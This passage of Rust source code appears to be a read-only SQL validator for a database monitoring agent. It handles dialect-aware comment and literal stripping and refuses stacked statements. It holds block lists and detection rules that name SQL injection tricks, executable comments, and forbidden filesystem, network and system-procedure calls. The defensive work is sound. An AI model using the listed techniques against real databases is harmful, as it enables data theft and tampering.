    "icebergazurecluster",
    "iceberghdfs",
    "iceberghdfscluster",
    "iceberglocal",
    "iceberglocalcluster",
    "deltalake",
    "deltalakes3",
    "deltalakes3cluster",
    "deltalakeazure",
    "deltalakeazurecluster",
    "deltalakehdfs",
    "deltalakehdfscluster",
    "deltalakecluster",
    "deltalakelocal",
    "deltalakelocalcluster",
    "hudi",
    "hudicluster",
    "hive",
    "hivecluster",
    "paimon",
    "paimoncluster",
    "arrowflight",
    "ytsaurus",
    "meilisearch",
    "loop",
    "fuzzquery",
    "throwif",
];
const BRACKET_REFUSAL: &str = "Close every square bracket, and leave quotes and comments out of \
     them: databases read those in two ways.";
const OPEN_END_REFUSAL: &str =
    "The query holds a quote, a square bracket or a comment that does not end.";

/// A literal or quoted name's body, from the quote at `at`: where it ends, past its closing
/// quote, or none when it never closes. A doubled quote is one quote of the body.
fn skip_quoted(chars: &[char], at: usize, quote: char) -> Option<usize> {
    let mut i = at + 1;
    while i < chars.len() {
        if chars[i] == quote && chars.get(i + 1) == Some(&quote) {
            i += 2;
            continue;
        }
        if chars[i] == quote {
            return Some(i + 1);
        }
        i += 1;
    }
    None
}

fn is_of_a_word(ch: char) -> bool {
    ch.is_alphanumeric() || ch == '_'
}

/// Skips the rest of a comment that ends with its line, from `at`.
fn skip_line(
    chars: &[char],
    at: usize,
    dialect: SqlReadOnlyDialect,
) -> Result<usize, &'static str> {
    let mut i = at;
    while i < chars.len() && chars[i] != '\n' {
        if chars[i] == '\r' {
            let is_alone = chars.get(i + 1).is_some_and(|next| *next != '\n');
            match dialect {
                SqlReadOnlyDialect::Postgres | SqlReadOnlyDialect::MsSql => return Ok(i),
                SqlReadOnlyDialect::MySql | SqlReadOnlyDialect::ClickHouse => {}
                SqlReadOnlyDialect::Oracle | SqlReadOnlyDialect::Generic if is_alone => {
                    return Err(LINE_END_REFUSAL);
                }
                SqlReadOnlyDialect::Oracle | SqlReadOnlyDialect::Generic => {}
            }
        }
        i += 1;
    }
    Ok(i)
}

/// Skips a `/* ... */` block comment starting at `at`. Refuses the comments that a database runs
/// (`/*!` MySQL and MariaDB, `/*M!` MariaDB, `/*T!` TiDB), the MySQL and TiDB optimizer hints
/// that lift a limit (`/*+ SET_VAR(max_execution_time=0) */`), nested `/*`, and unclosed block
/// comments.
fn skip_block_comment(
    chars: &[char],
    at: usize,
    dialect: SqlReadOnlyDialect,
) -> Result<usize, &'static str> {
    let is_run = match chars.get(at + 2) {
        Some('!') => true,
        Some(letter) => letter.is_ascii_alphabetic() && chars.get(at + 3) == Some(&'!'),
        None => false,
    };
    if is_run {
        return Err(RUN_COMMENT_REFUSAL);
    }
    let mut i = at + 2;
    while i < chars.len() {
        if chars[i] == '/' && chars.get(i + 1) == Some(&'*') {
            return Err(NESTED_COMMENT_REFUSAL);
        }
        if chars[i] == '*' && chars.get(i + 1) == Some(&'/') {
            let is_mysql_hint = chars.get(at + 2) == Some(&'+')
                && matches!(
                    dialect,
                    SqlReadOnlyDialect::MySql | SqlReadOnlyDialect::Generic
                );
            if is_mysql_hint && hint_lifts_a_limit(&chars[at + 3..i]) {
                return Err(LIMIT_HINT_REFUSAL);
            }
            return Ok(i + 2);
        }
        i += 1;
    }
    Err(OPEN_END_REFUSAL)
}

/// Whether the words of a MySQL or TiDB optimizer hint change a setting or a limit. One with a
/// quote counts too: `*/` between quotes does not end the hint there.
fn hint_lifts_a_limit(hint: &[char]) -> bool {
    let text: String = hint.iter().collect::<String>().to_ascii_lowercase();
    text.contains(['\'', '"', '`'])
        || [
            "set_var",
            "max_execution_time",
            "resource_group",
            "memory_quota",
        ]
        .iter()
        .any(|name| text.contains(name))
}

/// Skips a SQL Server `[...]` bracketed identifier starting at `at`. A doubled `]]` is an
/// escaped `]` inside the identifier. Returns the index past the closing `]`, or `None` if
/// unclosed.
fn skip_mssql_bracket_identifier(chars: &[char], at: usize) -> Option<usize> {
    let mut i = at + 1;
    while i < chars.len() {
        if chars[i] == ']' && chars.get(i + 1) == Some(&']') {
            i += 2;
            continue;
        }
        if chars[i] == ']' {
            return Some(i + 1);
        }
        i += 1;
    }
    None
}

/// Skips the number that begins at `at`, as SQL Server reads it: whole, with a fraction, with an
/// exponent, or hexadecimal.
fn skip_mssql_number(chars: &[char], at: usize) -> usize {
    let skip = |from: usize, is_digit: fn(&char) -> bool| {
        from + chars
            .iter()
            .skip(from)
            .take_while(|ch| is_digit(ch))
            .count()
    };
    if chars.get(at) == Some(&'0') && matches!(chars.get(at + 1), Some('x' | 'X')) {
        return skip(at + 2, char::is_ascii_hexdigit);
    }
    let mut end = skip(at, char::is_ascii_digit);
    if chars.get(end) == Some(&'.') {
        end = skip(end + 1, char::is_ascii_digit);
    }
    if matches!(chars.get(end), Some('e' | 'E')) {
        end = skip(end + 1, char::is_ascii_digit);
    }
    end
}

/// Whether SQL Server reads a minus after `before` as the sign of a number that `before` ends in,
/// as in `$-5`, `$ -5` and `5e-1`. No comment begins with that minus, whatever follows it.
fn ends_in_mssql_number_without_its_sign(before: &str) -> bool {
    let is_digit = |ch: char| ch.is_ascii_digit();
    let is_in_a_name =
        |text: &str| text.ends_with(|ch: char| is_of_a_word(ch) || matches!(ch, '@' | '#'));
    let money = before.trim_end_matches(' ');
    let is_money = match money.strip_suffix('$') {
        Some(rest) => !is_in_a_name(rest),
        None => money.ends_with(|ch: char| !ch.is_ascii() && !is_of_a_word(ch)),
    };
    let has_exponent = before
        .strip_suffix(|ch: char| matches!(ch, 'e' | 'E'))
        .is_some_and(|number| {
            let rest = number.trim_end_matches(is_digit);
            let has_digits = rest.len() < number.len();
            match rest.strip_suffix('.') {
                Some(whole) => has_digits || whole.ends_with(is_digit),
                None => has_digits && !is_in_a_name(rest),
            }
        });
    is_money || has_exponent
}

/// Returns `true` when `chars[at..]` begins a dollar-quoted / heredoc string delimiter
/// (`$$` or `$tag$`) for `dialect`.
/// - PostgreSQL (`dolq_start`/`dolq_cont`): leading char is letter, `_`, or non-ASCII (so `$1`
///   positional params return `false`).
/// - ClickHouse (`Lexer.cpp` `TokenType::HereDoc`): every tag char matches `isWordCharASCII`
///   (`[A-Za-z0-9_]`), including leading ASCII digits (`$1$...$1$`).
/// - Generic: union of PostgreSQL and ClickHouse rules (accepting leading ASCII digits as well)
///   so `$1$...$1$` is refused conservatively across dialects.
fn is_dollar_quote_tag(chars: &[char], at: usize, dialect: SqlReadOnlyDialect) -> bool {
    if chars.get(at) != Some(&'$') {
        return false;
    }
    let Some(&next) = chars.get(at + 1) else {
        return false;
    };
    if next == '$' {
        return true;
    }
    let valid_start = match dialect {
        SqlReadOnlyDialect::ClickHouse => next.is_ascii_alphanumeric() || next == '_',
        SqlReadOnlyDialect::Generic => {
            next.is_ascii_alphanumeric() || next == '_' || !next.is_ascii()
        }
        _ => next.is_ascii_alphabetic() || next == '_' || !next.is_ascii(),
    };
    if !valid_start {
        return false;
    }
    let mut i = at + 2;
    while i < chars.len() {
        let c = chars[i];
        if c == '$' {
            return true;
        }
        let valid_cont = match dialect {
            SqlReadOnlyDialect::ClickHouse => c.is_ascii_alphanumeric() || c == '_',
            _ => c.is_ascii_alphanumeric() || c == '_' || !c.is_ascii(),
        };
        if !valid_cont {
            return false;
        }
        i += 1;
    }
    false
}

/// Skips a PostgreSQL `$tag$...$tag$` text starting at `at`, or none when it never closes.
fn skip_dollar_quote(chars: &[char], at: usize) -> Option<usize> {
    let body = at + 2 + chars.iter().skip(at + 1).position(|ch| *ch == '$')?;
    let tag = &chars[at..body];
    let rest = &chars[body..];
    let end = rest.windows(tag.len()).position(|window| window == tag)?;
    Some(body + end + tag.len())
}

/// In [`SqlReadOnlyDialect::Generic`], returns `true` when a `[...]` bracketed span at `at`
/// could be parsed differently by SQL Server (as a bracketed identifier) vs PostgreSQL/ClickHouse
/// (as an array subscript) — e.g. unclosed `[`, comment openers (`--`, `/*`, `#`, `//`),
/// dollar-quote delimiters, or a quote inside `[...]` that does not close before `]`.
fn generic_bracket_is_ambiguous(chars: &[char], at: usize) -> bool {
    let Some(close_end) = skip_mssql_bracket_identifier(chars, at) else {
        return true;
    };
    let close_at = close_end - 1;
    let mut j = at + 1;
    while j < close_at {
        let c = chars[j];
        let next = chars.get(j + 1).copied();
        if matches!(c, '\'' | '"' | '`') {
            let Some(quote_end) = skip_quoted(chars, j, c) else {
                return true;
            };
            if quote_end > close_at {
                return true;
            }
            j = quote_end;
            continue;
        }
        if (c == '-' && next == Some('-'))
            || (c == '/' && matches!(next, Some('*') | Some('/')))
            || c == '#'
            || (c == '$' && is_dollar_quote_tag(chars, j, SqlReadOnlyDialect::Generic))
        {
            return true;
        }
        j += 1;
    }
    false
}

/// Whether every `(` and `)` in comment/literal-stripped SQL is balanced and never dips below
/// zero depth (preventing subquery breakout out of `FROM (\n...\n) AS oneuptime_check`).
pub fn has_balanced_parens(stripped_sql: &str) -> bool {
    let mut depth: i32 = 0;
    for ch in stripped_sql.chars() {
        match ch {
            '(' => depth += 1,
            ')' => {
                depth -= 1;
                if depth < 0 {
                    return false;
                }
            }
            _ => {}
        }
    }
    depth == 0
}

/// Whether `before` ends in an Oracle alternative-quote prefix (`q`, `Q`, `nq`, or `NQ`)
/// immediately before a single quote, not preceded by another identifier character.
fn ends_with_oracle_q_prefix(before: &str) -> bool {
    let mut rev = before.chars().rev();
    let Some(last) = rev.next() else {
        return false;
    };
    if !matches!(last, 'q' | 'Q') {
        return false;
    }
    match rev.next() {
        None => true,
        Some(prev) if !is_of_a_word(prev) => true,
        Some('n' | 'N') => rev.next().is_none_or(|before_n| !is_of_a_word(before_n)),
        _ => false,
    }
}

/// Dialect-aware comment and literal blanker: blanks comments, string literals, and quoted
/// identifiers in one pass using `dialect`'s lexing rules so comments inside quotes, quotes
/// inside comments, or dialect-specific syntax (`#`, MySQL `--<non-ws>`, PostgreSQL/ClickHouse
/// `$tag$`, SQL Server `[...]`, Oracle `q'...'`, BigQuery triple quotes) cannot smuggle stacked
/// statements or write keywords. A word that `dialect` begins right after a number has a blank
/// before it in what is left. What cannot be read in one way alone is refused, with a sentence
/// that says why.
pub fn strip_sql_comments_and_literals_for_dialect(
    sql: &str,
    dialect: SqlReadOnlyDialect,
) -> Result<String, String> {
    scan_sql_for_dialect(sql, dialect, false)
}

/// Like [`strip_sql_comments_and_literals_for_dialect`], but keeps double-quoted and backtick-
/// quoted identifiers unquoted (surrounded by spaces) while still blanking comments, single-quoted
/// strings, and dollar-quoted strings. Callers use this to catch quoted forbidden function calls
/// such as `` `url`(...) ``, `"file"(...)`, or `` `load_file`(...) `` across every dialect.
pub fn strip_sql_comments_and_string_literals_for_dialect(
    sql: &str,
    dialect: SqlReadOnlyDialect,
) -> Result<String, String> {
    scan_sql_for_dialect(sql, dialect, true)
}

fn scan_sql_for_dialect(
    sql: &str,
    dialect: SqlReadOnlyDialect,
    keep_quoted_identifiers: bool,
) -> Result<String, String> {
    if sql.contains('\0') {
        return Err(ZERO_CHARACTER_REFUSAL.to_string());
    }
    if sql.contains("\\'") || sql.contains("\\\"") || sql.contains("\\`") {
        return Err(BACKSLASH_REFUSAL.to_string());
    }
    let chars: Vec<char> = sql.chars().collect();
    let mut out = String::with_capacity(sql.len());
    let mut i = 0usize;
    while i < chars.len() {
        let ch = chars[i];
        let next = chars.get(i + 1).copied();
        if ch == '-' && next == Some('-') {
            let after = chars.get(i + 2);
            let mysql_sep = after.is_none_or(|c| c.is_ascii_whitespace() || c.is_ascii_control());
            match dialect {
                SqlReadOnlyDialect::MySql if !mysql_sep => {
                    // In MySQL, `--` followed by anything but an ASCII blank or control character
                    // is no comment.
                    out.push(ch);
                    i += 1;
                    continue;
                }
                SqlReadOnlyDialect::Generic if !mysql_sep => {
                    return Err(COMMENT_START_REFUSAL.to_string());
                }
                SqlReadOnlyDialect::MsSql
                    if !keep_quoted_identifiers && ends_in_mssql_number_without_its_sign(&out) =>
                {
                    return Err(NUMBER_SIGN_REFUSAL.to_string());
                }
                _ => {
                    out.push(' ');
                    i = skip_line(&chars, i + 2, dialect)?;
                    continue;
                }
            }
        }
        if ch == '#' {
            match dialect {
                SqlReadOnlyDialect::MySql | SqlReadOnlyDialect::ClickHouse => {
                    out.push(' ');
                    i = skip_line(&chars, i + 1, dialect)?;
                    continue;
                }
                SqlReadOnlyDialect::Generic => {
                    return Err(COMMENT_START_REFUSAL.to_string());
                }
                SqlReadOnlyDialect::Postgres
                | SqlReadOnlyDialect::MsSql
                | SqlReadOnlyDialect::Oracle => {}
            }
        }
        // Outside quotes it goes on with a hexadecimal number in the next line, or is money.
        if ch == '\\' && dialect == SqlReadOnlyDialect::MsSql {
            return Err(BACKSLASH_REFUSAL.to_string());
        }
        if ch == '/' && next == Some('/') {
            match dialect {
                SqlReadOnlyDialect::ClickHouse => {
                    out.push(' ');
                    i = skip_line(&chars, i + 2, dialect)?;
                    continue;
                }
                SqlReadOnlyDialect::Generic => {
                    return Err(COMMENT_START_REFUSAL.to_string());
                }
                _ => {}
            }
        }
        if ch == '/' && next == Some('*') {
            out.push(' ');
            i = skip_block_comment(&chars, i, dialect)?;
            continue;
        }
        if ch == '$'
            && matches!(
                dialect,
                SqlReadOnlyDialect::Postgres
                    | SqlReadOnlyDialect::ClickHouse
                    | SqlReadOnlyDialect::Generic
            )
            && is_dollar_quote_tag(&chars, i, dialect)
        {
            // After a name or a number the dollar sign may be a part of it, and what is not ASCII is
            // a part of a name.
            let is_in_a_word = |last: char| is_of_a_word(last) || last == '$' || !last.is_ascii();
            if dialect == SqlReadOnlyDialect::Generic || out.ends_with(is_in_a_word) {
                return Err(DOLLAR_QUOTE_REFUSAL.to_string());
            }
            out.push_str("''");
            i = skip_dollar_quote(&chars, i).ok_or(OPEN_END_REFUSAL)?;
            continue;
        }
        if ch.is_ascii_digit()
            && dialect == SqlReadOnlyDialect::MsSql
            && !out.ends_with(is_of_a_word)
        {
            let end = skip_mssql_number(&chars, i);
            out.extend(&chars[i..end]);
            if chars.get(end).copied().is_some_and(is_of_a_word) {
                out.push(' ');
            }
            i = end;
            continue;
        }
        if ch == '[' {
            match dialect {
                SqlReadOnlyDialect::MsSql => {
                    let Some(end) = skip_mssql_bracket_identifier(&chars, i) else {
                        return Err(OPEN_END_REFUSAL.to_string());
                    };
                    if keep_quoted_identifiers {
                        out.push(' ');
                        let mut j = i + 1;
                        let inner_end = end.saturating_sub(1);
                        while j < inner_end {
                            out.push(chars[j]);
                            if chars[j] == ']' && chars.get(j + 1) == Some(&']') {
                                j += 2;
                            } else {
                                j += 1;
                            }
                        }
                        out.push(' ');
                    } else {
                        out.push('[');
                        out.push(']');
                    }
                    i = end;
                    continue;
                }
                SqlReadOnlyDialect::Generic if generic_bracket_is_ambiguous(&chars, i) => {
                    return Err(BRACKET_REFUSAL.to_string());
                }
                _ => {}
            }
        }
        if matches!(ch, '\'' | '"' | '`') {
            if ch == '"'
                && matches!(
                    dialect,
                    SqlReadOnlyDialect::Postgres | SqlReadOnlyDialect::Generic
                )
                && i >= 2
                && chars[i - 1] == '&'
                && matches!(chars[i - 2], 'u' | 'U')
                && i.checked_sub(3)
                    .is_none_or(|prev| !is_of_a_word(chars[prev]) && chars[prev] != '$')
            {
                return Err(UNICODE_IDENT_REFUSAL.to_string());
            }
            if ch == '\''
                && matches!(
                    dialect,
                    SqlReadOnlyDialect::Oracle | SqlReadOnlyDialect::Generic
                )
                && ends_with_oracle_q_prefix(&out)
            {
                return Err(ORACLE_ALT_QUOTE_REFUSAL.to_string());
            }
            if matches!(ch, '\'' | '"')
                && dialect == SqlReadOnlyDialect::Generic
                && chars.get(i + 1) == Some(&ch)
                && chars.get(i + 2) == Some(&ch)
            {
                return Err(TRIPLE_QUOTE_REFUSAL.to_string());
            }
            let Some(end) = skip_quoted(&chars, i, ch) else {
                return Err(OPEN_END_REFUSAL.to_string());
            };
            // ClickHouse and BigQuery interpret backslash escapes (such as `\x75`, `\u0075`,
            // or `\``) inside BOTH double-quoted and backtick-quoted identifiers; refuse any
            // backslash inside quoted identifiers on those dialects so identifiers cannot
            // desynchronize or smuggle forbidden calls.
            if matches!(ch, '`' | '"')
                && matches!(
                    dialect,
                    SqlReadOnlyDialect::ClickHouse | SqlReadOnlyDialect::Generic
                )
                && chars[i + 1..end.saturating_sub(1)].contains(&'\\')
            {
                return Err(BACKSLASH_REFUSAL.to_string());
            }
            if keep_quoted_identifiers && matches!(ch, '"' | '`') {
                out.push(' ');
                let mut j = i + 1;
                let inner_end = end.saturating_sub(1);
                while j < inner_end {
                    out.push(chars[j]);
                    if chars[j] == ch && chars.get(j + 1) == Some(&ch) {
                        j += 2;
                    } else {
                        j += 1;
                    }
                }
                out.push(' ');
            } else {
                out.push(ch);
                out.push(ch);
            }
            i = end;
            continue;
        }
        out.push(ch);
        i += 1;
    }
    Ok(out)
}

/// The words that begin a statement of SQL Server. As a name each needs square brackets. `MERGE`
/// is not among them, as it names a way to join too: whoever checks a query refuses it with the
/// other words that write.
const MSSQL_STATEMENTS: [&str; 46] = [
    "add",
    "alter",
    "backup",
    "begin",
    "break",
    "bulk",
    "checkpoint",
    "close",
    "commit",
    "continue",
    "create",
    "dbcc",
    "deallocate",
    "declare",
    "delete",
    "deny",
    "drop",
    "exec",
    "execute",
    "goto",
    "grant",
    "if",
    "insert",
    "kill",
    "lineno",
    "open",
    "print",
    "raiserror",
    "readtext",
    "reconfigure",
    "restore",
    "return",
    "revert",
    "revoke",
    "rollback",
    "save",
    "set",
    "setuser",
    "shutdown",
    "truncate",
    "update",
    "updatetext",
    "use",
    "waitfor",
    "while",
    "writetext",
];

/// Whether SQL Server may read `ch` as a part of a name.
fn is_of_mssql_name(ch: char) -> bool {
    ch.is_ascii_alphanumeric()
        || matches!(ch, '_' | '@' | '#' | '$')
        || !(ch.is_ascii() || ch.is_whitespace())
}

/// The label that `stripped`, a query without its comments and quotes, has for SQL Server. In
/// parentheses a colon stands between a key and its value.
fn mssql_label(stripped: &str) -> Option<&str> {
    let mut depth = 0i32;
    for (at, byte) in stripped.bytes().enumerate() {
        depth += i32::from(byte == b'(') - i32::from(byte == b')');
        if byte != b':' || depth > 0 {
            continue;
        }
        let (before, after) = (&stripped[..at], &stripped[at + 1..]);
        if !before.ends_with(':') && !after.starts_with(':') {
            let name = before.trim_end_matches(is_of_a_word);
            return Some(&stripped[name.len()..=at]);
        }
    }
    None
}

/// What `stripped`, a query without its comments and quotes, holds for SQL Server besides one
/// `SELECT` or `WITH`: another first word, the word that begins a statement, a label, or the
/// `NEXT VALUE FOR` that takes a number from a sequence, which no rollback gives back. The other
/// databases take one statement alone, in a session that only reads.
pub fn beyond_one_select(stripped: &str, dialect: SqlReadOnlyDialect) -> Option<&str> {
    if dialect != SqlReadOnlyDialect::MsSql {
        return None;
    }
    let begin = stripped.trim_start();
    let first = &begin[..begin.len() - begin.trim_start_matches(is_of_mssql_name).len()];
    let reads = ["", "select", "with"];
    if !reads.iter().any(|word| word.eq_ignore_ascii_case(first)) {
        return Some(first);
    }
    if let Some(label) = mssql_label(stripped) {
        return Some(label);
    }
    let words = ascii_words(stripped);
    let is_any = |index: Option<usize>, names: &[&str]| {
        let word = index.and_then(|index| words.get(index));
        word.is_some_and(|(_, word)| names.iter().any(|name| name.eq_ignore_ascii_case(word)))
    };
    let (mut depth, mut is_read_to, mut selects, mut open_cases) = (0i32, 0, 0, 0u32);
    for (index, &(at, word)) in words.iter().enumerate() {
        for bracket in stripped[is_read_to..at].bytes() {
            depth += i32::from(bracket == b'(') - i32::from(bracket == b')');
        }
        is_read_to = at;
        let before = stripped[..at].trim_end();
        let is_after = |names: &[&str]| {
            let last = &before[before.trim_end_matches(is_of_mssql_name).len()..];
            names.iter().any(|name| name.eq_ignore_ascii_case(last))
        };
        let (this, next) = (Some(index), Some(index + 1));
        if is_any(this, &["next"]) && is_any(next, &["value"]) && is_any(Some(index + 2), &["for"])
        {
            let (at_for, _) = words[index + 2];
            return Some(&stripped[at..at_for + "for".len()]);
        }
        // As in `OPTION (USE HINT ('...'))`.
        let is_hint = is_any(this, &["use"]) && depth > 0;
        // `CASE ... END conversation` names a column.
        let is_whole = !stripped[..at].ends_with(is_of_mssql_name)
            && !stripped[at + word.len()..].starts_with(is_of_mssql_name);
        if is_any(this, &["case"]) && is_whole {
            open_cases += 1;
        }
        let ends = is_any(this, &["end"]);
        let ends_conversation = ends && open_cases == 0 && is_any(next, &["conversation"]);
        if ends {
            open_cases = open_cases.saturating_sub(1);
        }
        // `OFFSET 5 ROWS FETCH NEXT 5 ROWS ONLY` reads no cursor.
        let reads_cursor = is_any(this, &["fetch"])
            && !(is_after(&["row", "rows"])
                && is_any(next, &["first", "next"])
                && !is_any(Some(index + 2), &["from"]));
        // Additional T-SQL statement starters that do not require semicolons.
        let extra_tsql_stmt = (is_any(this, &["disable", "enable"]) && is_any(next, &["trigger"]))
            || (is_any(this, &["send"]) && is_any(next, &["on"]))
            || (is_any(this, &["move", "get"]) && is_any(next, &["conversation"]))
            || (is_any(this, &["receive"])
                && depth <= 0
                && !before.ends_with('.')
                && !is_after(&["as", "select", ","]))
            || (is_any(this, &["throw"])
                && depth <= 0
                && !before.ends_with('.')
                && !is_after(&["as", "select", ","]));
        if (is_any(this, &MSSQL_STATEMENTS) && !is_hint)
            || ends_conversation
            || reads_cursor
            || extra_tsql_stmt
        {
            return Some(word);
        }
        let joins = &["union", "all", "except", "intersect"];
        if depth <= 0 && is_any(this, &["select"]) && !is_after(joins) {
            selects += 1;
            if selects > 1 {
                return Some(word);
            }
        }
    }
    None
}

/// Validates a custom read-only SQL query under `dialect`: one `SELECT` or `WITH` statement, no
/// second statement after a semicolon outside a string, balanced parentheses, and no words that
/// change data or run side effects.
pub fn check_custom_sql_for_dialect(
    value: &str,
    dialect: SqlReadOnlyDialect,
) -> Result<String, DatabaseAgentRefusal> {
    let sql = without_trailing_semicolon(value);
    if sql.is_empty() {
        return refuse("Write the query the check runs.");
    }
    if utf16_len(sql) > DATABASE_AGENT_MAX_CUSTOM_SQL_LENGTH {
        return refuse(format!(
            "The query is longer than {DATABASE_AGENT_MAX_CUSTOM_SQL_LENGTH} characters."
        ));
    }
    let stripped =
        strip_sql_comments_and_literals_for_dialect(sql, dialect).map_err(DatabaseAgentRefusal)?;
    let without_strings = without_trailing_semicolon(&stripped);
    if without_strings.contains(';') {
        return refuse("The query must be one statement: nothing after a semicolon.");
    }
    if !starts_as_read(without_strings) {
        return refuse("The query must read: start it with SELECT or WITH.");
    }
    if !has_balanced_parens(without_strings) {
        return refuse(UNBALANCED_PARENS_REFUSAL);
    }
    if holds_write_word(without_strings) || beyond_one_select(without_strings, dialect).is_some() {
        return refuse(WRITE_REFUSAL);
    }
    let with_idents = strip_sql_comments_and_string_literals_for_dialect(sql, dialect)
        .map_err(DatabaseAgentRefusal)?;
    if find_forbidden_sql_function(sql, &with_idents).is_some() {
        return refuse(FORBIDDEN_FUNCTION_REFUSAL);
    }
    if dialect == SqlReadOnlyDialect::ClickHouse
        && (sets_clickhouse_limits_inline(&with_idents)
            || has_clickhouse_forbidden_call(&with_idents))
    {
        return refuse(CLICKHOUSE_EXTERNAL_REFUSAL);
    }
    Ok(sql.to_string())
}

/// The forbidden server-side, filesystem or network function that `sql` calls: one of
/// [`FORBIDDEN_SQL_FUNCTIONS_ALWAYS`], a quoted system procedure (`sp_*`/`xp_*`; unquoted ones are
/// words that write) or a Snowflake `SYSTEM$*` helper. `with_idents` is `sql` with its comments and
/// strings blanked and its quoted identifiers kept. A table or a column of such a name is no call.
pub fn find_forbidden_sql_function<'a>(sql: &str, with_idents: &'a str) -> Option<&'a str> {
    ascii_words(with_idents).into_iter().find_map(|(at, word)| {
        let lower = word.to_ascii_lowercase();
        let after = &with_idents[at + word.len()..];
        let is_forbidden = if lower == "system" && after.starts_with('$') {
            true
        } else if lower == READS_EVENT_FILES {
            is_forbidden_sql_call(&lower, after) && !reads_event_files_of_its_own(sql, after)
        } else {
            is_forbidden_sql_call(&lower, after)
        };
        is_forbidden.then_some(word)
    })
}

/// Whether `name` (in lower case), with `after` behind it, calls a function no read may call.
/// Oracle calls some without parentheses, as a member of their package.
pub fn is_forbidden_sql_call(name: &str, after: &str) -> bool {
    let after = after.trim_start();
    if after.starts_with('(') {
        return FORBIDDEN_SQL_FUNCTIONS_ALWAYS.contains(&name)
            || ((name.starts_with("xp_") || name.starts_with("sp_")) && name.len() > 3);
    }
    after.starts_with('.') && FORBIDDEN_ORACLE_MEMBER_PACKAGES.contains(&name)
}

/// SQL Server's reader of extended event files, which monitors of deadlocks call.
const READS_EVENT_FILES: &str = "fn_xe_file_target_read_file";

/// Whether the call of [`READS_EVENT_FILES`] with `after` behind its name names the files in a
/// text of its own, and no text of the query names another computer: SQL Server would sign in
/// there.
fn reads_event_files_of_its_own(sql: &str, after: &str) -> bool {
    let Some(first) = after.trim_start().strip_prefix('(').map(str::trim_start) else {
        return false;
    };
    let first = first.strip_prefix(['N', 'n']).unwrap_or(first);
    first
        .strip_prefix("''")
        .is_some_and(|rest| rest.trim_start().starts_with([',', ')']))
        && !sql.contains("\\\\")
        && !sql.contains("//")
        && !sql.contains("\\/")
        && !sql.contains("/\\")
}

/// The settings a ClickHouse query may set itself (`SETTINGS final = 1`): how it is read, and
/// never what it may do or how much it may take.
const CLICKHOUSE_INLINE_SETTINGS: [&str; 17] = [
    "aggregate_functions_null_for_empty",
    "any_join_distinct_right_table_keys",
    "distributed_product_mode",
    "final",
    "force_index_by_date",
    "force_primary_key",
    "group_by_use_nulls",
    "join_algorithm",
    "join_use_nulls",
    "max_threads",
    "optimize_aggregation_in_order",
    "optimize_move_to_prewhere",
    "optimize_read_in_order",
    "prefer_localhost_replica",
    "session_timezone",
    "skip_unavailable_shards",
    "transform_null_in",
];

/// Whether comment-and-string-stripped ClickHouse SQL (with quoted identifiers unquoted) sets
/// anything but [`CLICKHOUSE_INLINE_SETTINGS`] in a `SETTINGS <name> = ..., <name> = ...` clause.
pub fn sets_clickhouse_limits_inline(with_idents: &str) -> bool {
    ascii_words(with_idents)
        .into_iter()
        .filter(|(_, word)| word.eq_ignore_ascii_case("settings"))
        .any(|(at, word)| {
            let mut rest = with_idents[at + word.len()..].trim_start();
            loop {
                let name_length = rest
                    .bytes()
                    .take_while(|byte| byte.is_ascii_alphanumeric() || matches!(byte, b'_' | b'.'))
                    .count();
                let (name, after) = rest.split_at(name_length);
                let after = after.trim_start();
                // `custom . flag` too: whatever is assigned and is not of the list.
                let is_known =
                    CLICKHOUSE_INLINE_SETTINGS.contains(&name.to_ascii_lowercase().as_str());
                if name.is_empty() {
                    return false;
                }
                if after.starts_with('.') || (after.starts_with('=') && !is_known) {
                    return true;
                }
                let Some(next) = after_the_next_comma(after) else {
                    return false;
                };
                rest = next.trim_start();
            }
        })
}

/// What follows the next comma of `text` outside parentheses, or `None` where they close or the
/// text ends first.
fn after_the_next_comma(text: &str) -> Option<&str> {
    let mut depth = 0u32;
    for (at, byte) in text.bytes().enumerate() {
        match byte {
            b'(' | b'[' | b'{' => depth += 1,
            b')' | b']' | b'}' => depth = depth.checked_sub(1)?,
            b',' if depth == 0 => return Some(&text[at + 1..]),
            _ => {}
        }
    }
    None
}

/// Whether comment-and-string-stripped ClickHouse SQL (preserving quoted identifiers) calls an
/// external/filesystem table function such as `url(...)`, `` `url`(...) ``, or `"file"(...)`.
pub fn has_clickhouse_forbidden_call(with_idents: &str) -> bool {
    for (at, word) in ascii_words(with_idents) {
        let lower = word.to_ascii_lowercase();
        if CLICKHOUSE_FORBIDDEN_CALLS.contains(&lower.as_str()) {
            let after = with_idents[at + word.len()..].trim_start();
            if after.starts_with('(') {
                return true;
            }
        }
    }
    false
}

/// Validates a custom read-only SQL query for a [`DatabaseAgentEngine`].
pub fn check_custom_sql_for_engine(
    engine: DatabaseAgentEngine,
    value: &str,
) -> Result<String, DatabaseAgentRefusal> {
    check_custom_sql_for_dialect(value, SqlReadOnlyDialect::from(engine))
}

/// `buildDatabaseAgentCheckStatement`: the one statement a check runs, built on the agent.
pub fn build_check_statement(
    engine: DatabaseAgentEngine,
    check: &DatabaseAgentCheck,
    allows_custom_sql: bool,
) -> Result<DatabaseAgentStatement, DatabaseAgentRefusal> {
    let mut params = Vec::new();
    let table = table_reference(engine, &check.schema_name, &check.table_name)?;
    let segment = match check.segment_column.as_deref().filter(|s| !s.is_empty()) {
        Some(column) => Some(quote_identifier(engine, column)?),
        None => None,
    };
    if is_query_check_type(&check.check_type) && !allows_custom_sql {
        return refuse(CUSTOM_SQL_OFF_REFUSAL);
    }
    if check.check_type == FAILING_ROWS {
        return Ok(DatabaseAgentStatement {
            sql: format!(
                "SELECT COUNT(*) AS {DATABASE_AGENT_VALUE_ALIAS} FROM (\n{}\n) AS oneuptime_check",
                check_custom_sql_for_engine(
                    engine,
                    check.custom_sql.as_deref().unwrap_or_default()
                )?
            ),
            params,
            is_segmented: false,
        });
    }
    if check.check_type == CUSTOM_SQL {
        let sql =
            check_custom_sql_for_engine(engine, check.custom_sql.as_deref().unwrap_or_default())?;
        return Ok(DatabaseAgentStatement {
            sql: format!(
                "SELECT * FROM (\n{sql}\n) AS oneuptime_check LIMIT {MAX_SEGMENTS_PER_CHECK}"
            ),
            params,
            is_segmented: check
                .segment_column
                .as_deref()
                .is_some_and(|s| !s.is_empty()),
        });
    }
    if check.check_type == ORPHAN_COUNT {
        let (from, where_clause) = orphans_of(engine, check, &table)?;
        if let Some(segment) = segment {
            return Ok(DatabaseAgentStatement {
                sql: with_segments(
                    engine,
                    "COUNT(*)",
                    &from,
                    Some(&where_clause),
                    &format!("checked.{segment}"),
                ),
                params,
                is_segmented: true,
            });
        }
        return Ok(DatabaseAgentStatement {
            sql: format!(
